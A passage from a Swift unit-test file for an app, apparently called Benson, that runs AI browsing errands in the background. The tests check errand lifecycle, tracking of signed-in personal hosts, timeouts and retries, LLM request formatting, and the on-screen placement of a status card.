        XCTAssertEqual(desk.start(name: "Four", task: "a", url: nil, rules: .init(), means: waiting), .tooMany)
        XCTAssertNil(desk.find(nil))
        XCTAssertEqual(desk.find("Flights")?.id, desk.errands[0].id)
        XCTAssertEqual(desk.front?.name, "Find a mug")
        XCTAssertEqual(desk.note(at: Date())?.components(separatedBy: " (working for 0:0").count, 4, desk.note() ?? "")
        desk.errands[2].stop()
        XCTAssertEqual(desk.start(name: "Four", task: "a", url: nil, rules: .init(), means: waiting), .started("Four"))
        desk.close(desk.errands[3])
        XCTAssertEqual(desk.errands.map(\.name), ["Flights", "flights 2", "Find a mug"])
        XCTAssertEqual(desk.front?.name, "flights 2", "one that still works comes before one that is over")
        desk.stopAll()
        XCTAssertTrue(desk.errands.allSatisfy(\.state.isOver))
    }

    func testASiteWhereTheUserLentAHandIsTheirs() async throws {
        let desk = try desk()
        desk.start(name: "Shop", task: "a", url: nil, rules: .init(), means: waiting)
        let errand = desk.errands[0]
        try await load(Self.shop, in: errand.page, from: "https://www.shop.example/")
        desk.open(errand)
        XCTAssertTrue(errand.isHeld)
        XCTAssertFalse(desk.isPersonal("shop.example"), "only looking changes nothing")
        desk.userDidSomething()
        XCTAssertTrue(desk.isPersonal("orders.shop.example"))
        XCTAssertFalse(desk.isPersonal("other.example"))
        desk.letGo()
        XCTAssertFalse(errand.isHeld)
        await desk.clear()
        XCTAssertTrue(desk.errands.isEmpty)
        XCTAssertFalse(desk.isPersonal("shop.example"))
    }

    /// A sign-in can count for the hosts beside it, so what they show is taken for the user's too. It is no way from one to another.
    func testWhatASignInCoversAndWhatOnlyStandsBesideIt() async throws {
        let desk = try desk(older: ["older.example"])
        var means = waiting
        means.refusal = { _ in nil }
        desk.start(name: "Shop", task: "a", url: nil, rules: .init(), means: means)
        XCTAssertNil(desk.personalHost("shop.example"))
        for address in ["https://accounts.shop.example/", "https://one.github.io/", "https://www.mugs.example/", "https://pay.mugs.example/"] {
            try await load(Self.shop, in: desk.errands[0].page, from: address)
            desk.open(desk.errands[0])
            desk.userDidSomething()
            desk.letGo()
        }
        let hosts: [(String, String?)] = [("accounts.shop.example", "accounts.shop.example"), ("shop.example", "shop.example"), ("mail.shop.example", "mail.shop.example"), ("one.github.io", "one.github.io"), ("two.github.io", "two.github.io"),
                                          ("mugs.example", "mugs.example"), ("www.mugs.example", "mugs.example"), ("pay.mugs.example", "mugs.example"), ("www.older.example", "older.example"), ("mail.older.example", "mail.older.example"), ("other.example", nil)]
        for (host, theirs) in hosts { XCTAssertEqual(desk.personalHost(host), theirs, host) }
        await desk.clear()
        XCTAssertFalse(desk.hasPersonal)
        XCTAssertNil(desk.personalHost("older.example"))
    }

    func testTheModelHearsHowFarItIsAndWhatBecameOfTheLastOne() throws {
        let desk = try desk()
        XCTAssertEqual(desk.whatIsThere, "none is running")
        desk.start(name: "Flights", task: "a", url: nil, rules: .init(), means: waiting)
        let errand = desk.errands[0], later = errand.startedAt.addingTimeInterval(75)
        XCTAssertTrue(errand.progress(at: later).hasPrefix("working for 1:15 min, looked at 0 pages"), errand.progress(at: later))
        XCTAssertEqual(errand.clock(at: errand.startedAt.addingTimeInterval(3_723)), "1:02:03")
        XCTAssertTrue(desk.whatIsThere.hasPrefix("BACKGROUND TASKS: Flights"))
        desk.close(errand)
        XCTAssertEqual(errand.state, .stopped("Stopped"))
        XCTAssertEqual(desk.whatIsThere, "none is running. The last one, Flights, was closed while it was still at work")
        let shown = errand.clock(at: later)
        XCTAssertEqual(shown, errand.clock(at: later.addingTimeInterval(60)), "the clock stands still once it is over")
    }

    func testStopEndsWhatIsStillAtWorkAndLeavesAnAnswerThere() async throws {
        let desk = try desk()
        XCTAssertFalse(desk.isAtWork)
        XCTAssertEqual(desk.stopWorking(), 0)
        for name in ["Flights", "Hotels"] { desk.start(name: name, task: "a", url: nil, rules: .init(), means: waiting) }
        desk.errands[0].stop()
        XCTAssertTrue(desk.isAtWork)
        XCTAssertEqual(desk.stopWorking(), 1)
        XCTAssertEqual(desk.errands.map(\.name), ["Flights"], "one that is over is not at work")
        XCTAssertFalse(desk.isAtWork)
    }

    // MARK: - Nothing keeps it for ever

    /// WebKit never answers a question to a page that has gone elsewhere meanwhile.
    func testAPageThatGoesElsewhereKeepsNobodyWaiting() async throws {
        let page = try await shopPage()
        // The page never comes to rest, and then it is another one.
        _ = try await page.view.evaluateJavaScript("setInterval(() => { document.body.append('.') }, 20); 0")
        let began = ContinuousClock.now
        async let rested: Void = page.rest(atMost: .seconds(20))
        try await Task.sleep(for: .milliseconds(600))
        try await load(Self.shop, in: page, from: "https://other.shop.example/")
        await rested
        XCTAssertLessThan(ContinuousClock.now - began, .seconds(8))
        let look = await page.look()
        XCTAssertNil(look.problem)
        XCTAssertTrue(look.text?.contains("Blue mug") == true)
    }

    func testAPageThatNeverAnswersIsReportedToTheAI() async throws {
        let page = try await shopPage()
        page.endCalls(with: ErrandPage.Gone())
        // An open question ends when the task is stopped.
        _ = try await page.view.evaluateJavaScript("setInterval(() => { document.body.append('.') }, 20); 0")
        let errand = errand(page) { _ in try await Task.sleep(for: .seconds(60)); return "" }
        let began = ContinuousClock.now
        async let rested: Void = page.rest(atMost: .seconds(20))
        try await Task.sleep(for: .milliseconds(500))
        errand.stop()
        await rested
        XCTAssertLessThan(ContinuousClock.now - began, .seconds(3))
    }

    func testAnAnswerThatNeverComesIsGivenUp() async throws {
        let began = ContinuousClock.now
        do {
            _ = try await SideRequest.within(.milliseconds(200)) { try await Task.sleep(for: .seconds(30)); return 1 }
            XCTFail("it should have given up")
        } catch { XCTAssertTrue(SideRequest.mayPass(error), "and it is asked again") }
        XCTAssertLessThan(ContinuousClock.now - began, .seconds(3))
        let quick = try await SideRequest.within(.seconds(5)) { 7 }
        XCTAssertEqual(quick, 7)
    }

    func testItSaysWhatKeepsIt() async throws {
        let page = try await shopPage()
        let errand = errand(page) { _ in try await Task.sleep(for: .seconds(60)); return "" }
        errand.start()
        for _ in 0..<200 where errand.looks == 0 { try await Task.sleep(for: .milliseconds(25)) }
        try await Task.sleep(for: .milliseconds(100))
        XCTAssertNil(errand.isKept(at: Date()), "a moment is nothing special")
        XCTAssertEqual(errand.words(at: Date().addingTimeInterval(30)), "Starting, waiting for the AI")
        errand.isHeld = true
        XCTAssertNil(errand.isKept(at: Date().addingTimeInterval(30)), "then it waits for the user")
        errand.stop()
        XCTAssertEqual(errand.words(at: Date().addingTimeInterval(30)), "Stopped")
    }

    // MARK: - Where the user puts it

    private let screen = CGRect(x: 0, y: 70, width: 1512, height: 880)

    func testItStaysWhereItWasPutAndGrowsAwayFromTheEdge() {
        XCTAssertEqual(ErrandSpot().frame(for: CGSize(width: 312, height: 300), in: screen), CGRect(x: 1184, y: 86, width: 312, height: 300), "bottom right to begin with")
        for (x, y) in [(20.0, 90.0), (1_100, 90), (20, 600), (1_150, 620), (600, 400)] {
            let put = CGRect(x: x, y: y, width: 312, height: 300), spot = ErrandSpot(put, width: 312, in: screen, display: "a")
            XCTAssertEqual(spot.frame(for: put.size, in: screen), put)
            let grown = spot.frame(for: CGSize(width: 312, height: 380), in: screen)
            XCTAssertEqual(spot.isTop ? grown.maxY : grown.minY, spot.isTop ? put.maxY : put.minY)
            // A line in the same corner, and the card again.
            let line = spot.frame(for: CGSize(width: 264, height: 34), in: screen)
            XCTAssertEqual(spot.isRight ? line.maxX : line.minX, spot.isRight ? put.maxX : put.minX)
        }
    }

    func testItNeverGetsLost() {
        let size = CGSize(width: 312, height: 300)
        // Pushed half over the edge it may stay there, and a question brings all of it back.
        let half = ErrandSpot(CGRect(x: 1_400, y: 200, width: 312, height: 300), width: 312, in: screen, display: nil)
        XCTAssertEqual(half.frame(for: size, in: screen).minX, 1_400)
        XCTAssertEqual(half.frame(for: size, in: screen, isWhole: true).maxX, screen.maxX)
        // Pushed out altogether, a piece of it stays.
        let out = ErrandSpot(CGRect(x: 3_000, y: -900, width: 312, height: 300), width: 312, in: screen, display: nil).frame(for: size, in: screen)
        XCTAssertGreaterThanOrEqual(screen.maxX - out.minX, ErrandSpot.handle.width)
        XCTAssertGreaterThanOrEqual(out.maxY - screen.minY, ErrandSpot.handle.height)
        // On a smaller screen it is still all there.
        let small = CGRect(x: 0, y: 0, width: 800, height: 500)
        XCTAssertTrue(small.contains(ErrandSpot(CGRect(x: 100, y: 500, width: 312, height: 300), width: 312, in: screen, display: nil).frame(for: size, in: small)))
    }

    func testItsPlaceIsKept() throws {
        let defaults = try XCTUnwrap(UserDefaults(suiteName: "errand-spot-tests"))
        defaults.removePersistentDomain(forName: "errand-spot-tests")
        XCTAssertEqual(ErrandSpot.load(from: defaults), ErrandSpot())
        let spot = ErrandSpot(CGRect(x: 40, y: 600, width: 420, height: 380), width: 420, in: screen, display: "b")
        spot.save(to: defaults)
        XCTAssertEqual(ErrandSpot.load(from: defaults), spot)
        defaults.set(Data("nonsense".utf8), forKey: ErrandSpot.storageKey)
        XCTAssertEqual(ErrandSpot.load(from: defaults), ErrandSpot())
    }

    func testEveryEdgeAndCornerCanBePulled() {
        let size = CGSize(width: 312, height: 300)
        for (x, y, edge) in [(2.0, 150.0, ErrandEdge.left), (310, 150, .right), (150, 2, .bottom), (150, 298, .top), (10, 10, [.left, .bottom]), (303, 292, [.right, .top]),
                             (-2, 150, .left), (150, 150, []), (40, 40, []), (8, 150, .left), (12, 150, []), (4, 28, [.left, .bottom]), (285, 295, [.right, .top]), (22, 22, [])] {
            XCTAssertEqual(ErrandEdge.at(CGPoint(x: x, y: y), of: size), edge, "\(x), \(y)")
        }
        let start = CGRect(x: 1_184, y: 86, width: 312, height: 306), ratio = 1.5, words = 98.0
        func width(_ edge: ErrandEdge, _ x: Double, _ y: Double) -> Double { edge.width(start, pulledBy: CGSize(width: x, height: y), words: words, ratio: ratio, in: screen) }
        XCTAssertEqual(width(.left, -100, 0), 412)
        XCTAssertEqual(width(.right, 50, 0), 362)
        XCTAssertEqual(width(.top, 0, 40), 372, "the picture keeps its shape")
        XCTAssertEqual(width([.left, .top], -10, 100), 462, "the way that the mouse went further")
        XCTAssertEqual(width(.left, 900, 0), ErrandSpot.narrowest)
        XCTAssertEqual(width(.left, -9_000, 0), ((screen.height - words) * ratio).rounded(), "no taller than the screen")
        // The side across from the pulled one stays.
        XCTAssertEqual(ErrandEdge.left.settled(start, to: CGSize(width: 412, height: 370), in: screen).maxX, start.maxX)
        XCTAssertEqual(ErrandEdge.right.settled(start, to: CGSize(width: 412, height: 370), in: screen).minX, start.minX)
        XCTAssertEqual(ErrandEdge.bottom.settled(start, to: CGSize(width: 412, height: 370), in: screen).maxY, start.maxY)
    }

    func testAQuestionOpensTheLineAndTheAnswerClosesItAgain() {
        var folding = ErrandFolding()
        folding.asks("one")
        XCTAssertFalse(folding.isFolded, "nobody folded it")
        folding.asks(nil)
        XCTAssertFalse(folding.isFolded)
        folding.user(folds: true, question: nil)
        folding.asks(nil)
        XCTAssertTrue(folding.isFolded)
        folding.asks("one")
        XCTAssertFalse(folding.isFolded)
        folding.asks("two")
        XCTAssertFalse(folding.isFolded, "the next one follows at once")
        folding.asks(nil)
        XCTAssertTrue(folding.isFolded)
        // Put away while it asks, it stays away until something else is asked.
        folding.asks("three")
        folding.user(folds: true, question: "three")
        folding.asks("three")
        XCTAssertTrue(folding.isFolded)
        folding.asks("four")
        XCTAssertFalse(folding.isFolded)
    }

    // MARK: - The rest of Benson

    func testTheModelIsToldOfItAndASkillLooksInstead() {
        XCTAssertTrue(JarvisPrompts.executeBatchSchemaOrderedJSON.contains("\"background\""))
        guard case .look = SkillStepBuilder.build(ActionStep(op: "background")) else { return XCTFail("a skill does it by looking") }
    }

    func testTheAIGetsTheWholeTalkInItsOwnWay() throws {
        let turns = [SideRequest.Turn(isUser: true, text: "a"), .init(isUser: false, text: "b"), .init(isUser: true, text: "c")]
        func body(_ api: SideRequest.API) throws -> [String: Any] {
            let request = try SideRequest(route: .init(api: api, modelID: "m", key: "k", baseURL: api == .chat ? "https://example.com/v1" : nil), instructions: "do", turns: turns).request(token: "k")
            return try XCTUnwrap(JSONSerialization.jsonObject(with: try XCTUnwrap(request.httpBody)) as? [String: Any])
        }
        let claude = try body(.messages)
        XCTAssertEqual((claude["messages"] as? [[String: String]])?.map { $0["role"] }, ["user", "assistant", "user"])
        XCTAssertEqual(claude["max_tokens"] as? Int, 2_000)
        XCTAssertEqual((try body(.chat)["messages"] as? [[String: String]])?.map { $0["role"] }, ["system", "user", "assistant", "user"])
        let openAI = try XCTUnwrap(try body(.responses)["input"] as? [[String: Any]])
        XCTAssertEqual(openAI.compactMap { ($0["content"] as? [[String: String]])?.first?["type"] }, ["input_text", "output_text", "input_text"])
    }

    func testOnlyAPassingProblemIsTriedAgain() {
        for status in [408, 429, 500, 529] { XCTAssertTrue(SideRequest.mayPass(LLMClientError.httpError(status, "")), "\(status)") }
        for status in [400, 401, 402, 403] { XCTAssertFalse(SideRequest.mayPass(LLMClientError.httpError(status, "")), "\(status)") }
        XCTAssertTrue(SideRequest.mayPass(URLError(.timedOut)))
        XCTAssertFalse(SideRequest.mayPass(URLError(.notConnectedToInternet)))
    }

    /// Pictures of the card, only when asked for: BENSON_ERRAND_SNAPSHOT_DIR=/some/folder.
    func testPictures() async throws {
        guard let folder = ProcessInfo.processInfo.environment["BENSON_ERRAND_SNAPSHOT_DIR"] else { throw XCTSkip("no folder given") }
        let desk = try desk()
        for name in ["Flights to Lisbon", "Blue mug"] { desk.start(name: name, task: "a", url: nil, rules: .init(own: "a"), means: waiting) }
        let page = try await shopPage()
        let answers = ["asking": #"{"note":"Ordering","steps":[{"op":"click","id":"PLACE"}]}"#, "question": #"{"steps":[{"op":"ask","text":"There are two sizes, small and large. Which one do you want?"}]}"#,
                       "done": #"{"steps":[{"op":"done","text":"The cheapest blue mug is R120 at Mugs & More, in stock. The next one is R149 with free delivery."}]}"#]
        for (name, answer) in answers {
            let own = try self.desk()
            own.start(name: "Blue mug", task: "a", url: nil, rules: .init(own: "a"), means: .init(ask: { turns in answer.replacingOccurrences(of: "PLACE", with: Self.id("Place order", turns)) }, refusal: { _ in nil }))
            own.errands[0].page.view.loadHTMLString(Self.shop, baseURL: URL(string: "https://shop.example/"))
            await wait(own.errands[0]) { $0 != .working }
            try draw(own, to: folder + "/\(name).png")
        }
        try draw(desk, to: folder + "/working.png")
        let look = ErrandCardLook()
        look.shape = .folded
        try draw(desk, look, to: folder + "/folded.png")
        for (width, name) in [(ErrandSpot.narrowest, "narrow"), (560, "wide")] {
            let look = ErrandCardLook()
            (look.width, look.isTop) = (width, true)
            try draw(desk, look, to: folder + "/\(name).png")
        }
        let full = ErrandCardLook()
        (full.shape, full.room, full.top) = (.full, CGSize(width: 1512, height: 982), 33)
        try draw(desk, full, to: folder + "/full.png")
        page.close()
    }

    private func draw(_ desk: ErrandDesk, _ look: ErrandCardLook = ErrandCardLook(), to path: String) throws {
        let view = NSHostingView(rootView: ErrandCard(desk: desk, look: look))
        view.frame = NSRect(origin: .zero, size: view.fittingSize)
        view.layoutSubtreeIfNeeded()
        let picture = try XCTUnwrap(view.bitmapImageRepForCachingDisplay(in: view.bounds))
        view.cacheDisplay(in: view.bounds, to: picture)
        try XCTUnwrap(picture.representation(using: .png, properties: [:])).write(to: URL(fileURLWithPath: path))
    }
}
